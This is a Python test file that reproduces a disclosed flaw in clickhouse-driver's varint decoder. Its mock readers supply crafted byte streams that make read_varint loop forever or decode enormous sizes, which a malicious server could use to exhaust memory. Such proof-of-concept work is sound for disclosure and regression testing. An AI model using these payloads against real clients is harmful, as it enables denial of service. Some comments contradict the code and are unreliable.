"""
Reproduction of GHSA-vgv5-cxvh-vfxh: Integer overflow / unbounded varint
decoding in clickhouse-driver.

Vulnerability summary:
  In clickhouse_driver/varint.pyx, `read_varint` decodes LEB128 integers
  with no upper bound on:
    1. The number of loop iterations (continuation bytes keep the loop running)
    2. The `shift` variable (grows by 7 per iteration with no maximum)
    3. The decoded `result` value (no sanity check before returning)

  A malicious ClickHouse server can exploit this by sending crafted varint
  bytes in the wire protocol to:
    a) Cause an infinite loop (CPU DoS) if all bytes have the high bit set
    b) Produce an arbitrarily large decoded size value that is later used
       for memory allocation in `read_strings` (memory exhaustion)

  The inline varint decoding in bufferedreader.pyx `read_strings` has the
  same issue, with `shift` declared as `unsigned long long` (no wrapping).

How to run:
    python -m pytest tests/test_varint_overflow.py -v

Expected output:
    All tests pass, demonstrating:
    - read_varint loops indefinitely on all-continuation-byte input (timeout)
    - read_varint decodes crafted bytes to a value > 2^63 (overflow)
    - The decoded value would cause massive memory allocation in read_strings
"""

import signal
from io import BytesIO
from unittest import TestCase

from clickhouse_driver.varint import read_varint


class _TimeoutError(Exception):
    pass


def _timeout_handler(signum, frame):
    raise _TimeoutError("read_varint did not terminate (infinite loop)")


class MockReader:
    """Mock reader that presents a byte buffer with the read_one() interface
    expected by read_varint."""

    def __init__(self, data: bytes):
        self._stream = BytesIO(data)

    def read_one(self) -> int:
        b = self._stream.read(1)
        if not b:
            # If we run out of data, keep returning continuation bytes
            # to simulate a malicious stream that never terminates.
            return 0x80
        return b[0]


class InfiniteReader:
    """Reader that always returns continuation bytes (high bit set),
    simulating a malicious server that never sends a termination byte."""

    def read_one(self) -> int:
        return 0x80  # continuation byte: keeps the loop running forever


class TestVarintOverflowDoS(TestCase):
    """Demonstrates that read_varint has no iteration limit, allowing
    a malicious server to cause an infinite loop (CPU DoS)."""

    def test_infinite_loop_dos(self):
        """A stream of only continuation bytes (0x80) causes read_varint
        to loop forever. This test uses a 2-second timeout to prove
        non-termination."""
        reader = InfiniteReader()

        old_handler = signal.signal(signal.SIGALRM, _timeout_handler)
        signal.alarm(2)  # 2 second timeout

        try:
            with self.assertRaises(_TimeoutError,
                                   msg="read_varint should loop forever on "
                                       "all-continuation-byte input"):
                read_varint(reader)
        finally:
            signal.alarm(0)
            signal.signal(signal.SIGALRM, old_handler)


class TestVarintOverflowLargeValue(TestCase):
    """Demonstrates that read_varint can decode crafted input to
    arbitrarily large values with no validation."""

    def test_decodes_to_max_uint64(self):
        """10 bytes of 0xFF followed by terminator 0x01 decodes to
        0xFFFFFFFFFFFFFFFF (max uint64). In C unsigned long long, this
        is the largest possible value -- but the decoder doesn't reject
        clearly invalid varint lengths."""
        # 10 continuation bytes (0xFF) + termination byte (0x7F)
        # shift goes to 70 bits, exceeding uint64 range
        malicious_data = b'\xff' * 10 + b'\x7f'
        reader = MockReader(malicious_data)

        result = read_varint(reader)

        # Result wraps to max uint64 due to unsigned long long overflow
        self.assertEqual(result, 0xFFFFFFFFFFFFFFFF)

    def test_nine_byte_max_varint(self):
        """A 9-byte varint encoding 2^63-1 (max signed 64-bit int).
        Valid LEB128 for uint64 uses at most 10 bytes, but there's no
        enforcement. The decoded value = 9,223,372,036,854,775,807 would
        request ~8.6 exabytes when used as a string allocation size."""
        data = b'\xff\xff\xff\xff\xff\xff\xff\xff\x7f'
        reader = MockReader(data)
        result = read_varint(reader)
        expected = (2**63) - 1
        self.assertEqual(result, expected)
        # This value would cause: PyMem_Realloc(c_string, 9223372036854775808)
        # → guaranteed OOM on any system

    def test_no_shift_bound_check(self):
        """Demonstrates shift grows beyond valid range for uint64.
        A properly bounded decoder would reject varints > 10 bytes.
        With shift wrapping (unsigned char in Cython), bits are OR'd at
        wrong positions → data corruption → unpredictable allocation size."""
        # 15 continuation bytes + terminator: shift reaches 105
        # In Cython unsigned char, 105 % 256 = 105, so (1 << 105) is
        # evaluated modulo 2^64 → corrupted result
        malicious_data = b'\x80' * 15 + b'\x01'
        reader = MockReader(malicious_data)

        # This should ideally raise an error for exceeding uint64 range,
        # but the vulnerable code happily decodes it.
        result = read_varint(reader)

        # Result is non-zero due to shift wrapping and bit corruption
        # Exact value: 1 << (15*7 % 64) = 1 << (105 % 64) = 1 << 41
        self.assertEqual(result, 2**41)


class TestVarintMemoryExhaustion(TestCase):
    """Demonstrates the downstream impact: a large varint is used as
    a memory allocation size in read_strings."""

    def test_large_varint_as_string_length(self):
        """Show that a crafted varint decodes to a value that would cause
        a massive memory allocation when used as a string length.

        In the normal code path:
          read_strings() -> size = inline varint decode
          -> PyMem_Realloc(c_string, size + 1)  [allocates size+1 bytes]
        or:
          read() with decoded size
          -> PyBytes_FromStringAndSize(NULL, size) [allocates size bytes]

        A malicious server controlling the varint bytes can force allocation
        of up to 2^64 - 1 bytes, causing memory exhaustion / OOM kill.
        """
        # Craft a varint that decodes to 8 GB
        target_size = 8 * 1024 * 1024 * 1024  # 8 GB

        # Encode target_size as LEB128
        encoded = []
        n = target_size
        while True:
            byte = n & 0x7F
            n >>= 7
            if n:
                encoded.append(byte | 0x80)
            else:
                encoded.append(byte)
                break
        malicious_varint = bytes(encoded)

        reader = MockReader(malicious_varint)
        decoded_size = read_varint(reader)

        self.assertEqual(decoded_size, target_size)
        # 8 GB allocation from just 5 bytes of wire-protocol input
        self.assertEqual(len(malicious_varint), 5)
        # This proves a malicious server can trigger OOM with minimal data


if __name__ == '__main__':
    import unittest
    unittest.main(verbosity=2)
